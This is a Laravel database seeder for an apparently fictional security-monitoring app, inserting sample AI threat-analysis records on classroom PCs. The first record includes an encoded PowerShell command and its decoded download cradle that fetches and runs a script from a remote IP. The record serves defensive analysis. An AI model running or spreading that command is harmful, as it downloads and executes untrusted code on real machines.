<?php

namespace Database\Seeders;

use Illuminate\Database\Seeder;
use Illuminate\Support\Facades\DB;

class AiAnalysisSeeder extends Seeder
{
    public function run(): void
    {
        $adminId   = DB::table('users')->where('email', 'admin@sentinel.dev')->value('id');
        $analystId = DB::table('users')->where('email', 'analyst@sentinel.dev')->value('id');

        $psEvent  = DB::table('security_events')->where('event_type', 'powershell_execution')->value('id');
        $inc001   = DB::table('incidents')->where('incident_number', 'INC-2026-001')->value('id');
        $inc002   = DB::table('incidents')->where('incident_number', 'INC-2026-002')->value('id');

        $now = now();

        DB::table('ai_analyses')->insert([
            // Completed — threat analysis on the PowerShell event
            [
                'user_id'          => $analystId,
                'security_event_id'=> $psEvent,
                'incident_id'      => $inc002,
                'analysis_type'    => 'threat_analysis',
                'model_name'       => 'llama3.2',
                'status'           => 'completed',
                'input'            => json_encode([
                    'prompt' => 'Analyze this security event: EXCEL.EXE spawned cmd.exe on CLASSROOM-PC-07, followed by an encoded PowerShell command: powershell -enc SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vNDUuMzMuMzIuMTU2L3BheWxvYWQnKQ==. What MITRE ATT&CK techniques are being used? What is the likely attack goal and what should be done immediately?',
                ]),
                'result'           => json_encode([
                    'response' => "THREAT ANALYSIS SUMMARY\n\nMITRE ATT&CK Techniques Identified:\n- T1566.001 (Phishing: Spearphishing Attachment) — Likely delivery via malicious Excel macro\n- T1059.003 (Command and Scripting Interpreter: Windows Command Shell) — cmd.exe spawned by Excel\n- T1059.001 (Command and Scripting Interpreter: PowerShell) — Encoded PowerShell for stealth\n- T1105 (Ingress Tool Transfer) — Downloading payload from remote server\n\nDecoded Command:\nIEX (New-Object Net.WebClient).DownloadString('http://45.33.32.156/payload')\nThis downloads and immediately executes a script from an external server — classic download cradle pattern.\n\nLikely Attack Goal:\n1. Initial code execution via Excel macro (phishing document)\n2. Download additional payload (possible RAT or Cobalt Strike stager)\n3. Establish C2 channel back to 45.33.32.156\n4. Credential theft and lateral movement (confirmed by subsequent LSASS access)\n\nImmediate Actions Required:\n1. ISOLATE CLASSROOM-PC-07 from network immediately\n2. Kill helper.exe process (PID 6241) if still running\n3. Remove registry persistence key: HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WindowsDefenderHelper\n4. Block outbound traffic to 45.33.32.156 at firewall\n5. Change all passwords for accounts logged into PC-07 in last 48 hours\n6. Reimage machine from clean backup\n7. Check all other machines for same registry key or process name",
                ]),
                'error_message'    => null,
                'started_at'       => '2026-12-07 15:05:00',
                'completed_at'     => '2026-12-07 15:06:47',
                'created_at'       => '2026-12-07 15:04:55',
                'updated_at'       => '2026-12-07 15:06:47',
            ],

            // Completed — incident triage on brute force incident
            [
                'user_id'          => $adminId,
                'security_event_id'=> null,
                'incident_id'      => $inc001,
                'analysis_type'    => 'incident_triage',
                'model_name'       => 'llama3.2',
                'status'           => 'completed',
                'input'            => json_encode([
                    'prompt' => 'Triage this incident: 5 failed login attempts on the administrator account from internal IP 192.168.1.44 (CLASSROOM-PC-05) within 36 seconds at 2:14 AM. The source is an internal student machine. What is the risk level, what could be happening, and what are the next steps?',
                ]),
                'result'           => json_encode([
                    'response' => "INCIDENT TRIAGE REPORT\n\nRisk Level: HIGH → Upgrade to CRITICAL if source machine is compromised\n\nScenario Analysis (ranked by probability):\n1. [65%] Student running brute force tool (Hydra, Medusa) deliberately — insider threat / policy violation\n2. [25%] Student machine is compromised and being used as a pivot point by an external attacker\n3. [10%] Automated credential stuffing from malware installed on student machine\n\nKill Chain Position: Initial Access (TA0001) — attacker attempting to gain admin access\nMITRE Technique: T1110 (Brute Force)\n\nRisk Factors:\n- 2:14 AM timing is suspicious — no student should be on campus machines at that hour\n- Internal source IP means attacker already has network access or machine access\n- Administrator account targeted specifically — high-value target\n\nImmediate Next Steps:\n1. Identify who has physical access to CLASSROOM-PC-05 at 2:14 AM\n2. Check if PC-05 itself was physically accessed or if it was remote session\n3. Review PC-05 login events — was there a successful logon before 2:14 AM?\n4. Check for tools installed on PC-05 (Hydra, THC, Nmap signatures)\n5. If student tool: disciplinary action + policy enforcement\n6. If compromised machine: treat as full incident, isolate PC-05, full forensic review",
                ]),
                'error_message'    => null,
                'started_at'       => '2026-12-05 09:30:00',
                'completed_at'     => '2026-12-05 09:31:22',
                'created_at'       => '2026-12-05 09:29:50',
                'updated_at'       => '2026-12-05 09:31:22',
            ],

            // Failed — Ollama was not running
            [
                'user_id'          => $analystId,
                'security_event_id'=> null,
                'incident_id'      => null,
                'analysis_type'    => 'log_summary',
                'model_name'       => 'llama3.2',
                'status'           => 'failed',
                'input'            => json_encode([
                    'prompt' => 'Summarize all security events from the past 7 days. Identify patterns, most affected machines, and top threat types.',
                ]),
                'result'           => null,
                'error_message'    => 'Ollama request failed: Connection refused — http://localhost:11434/api/generate. Ensure Ollama is running: ollama serve',
                'started_at'       => '2026-12-08 07:00:00',
                'completed_at'     => '2026-12-08 07:02:00',
                'created_at'       => '2026-12-08 06:59:50',
                'updated_at'       => '2026-12-08 07:02:00',
            ],

            // Pending — queued but not yet processed
            [
                'user_id'          => $adminId,
                'security_event_id'=> null,
                'incident_id'      => $inc002,
                'analysis_type'    => 'vulnerability_scan',
                'model_name'       => 'llama3.2',
                'status'           => 'pending',
                'input'            => json_encode([
                    'prompt' => 'The malware on CLASSROOM-PC-07 accessed lsass.exe memory. CVE-2024-21338 (Windows Kernel EoP) was used by Lazarus Group to bypass EDR kernel callbacks. Explain if this CVE could be related to the LSASS dump attempt and what patches should be applied to the classroom machines.',
                ]),
                'result'           => null,
                'error_message'    => null,
                'started_at'       => null,
                'completed_at'     => null,
                'created_at'       => $now,
                'updated_at'       => $now,
            ],
        ]);
    }
}
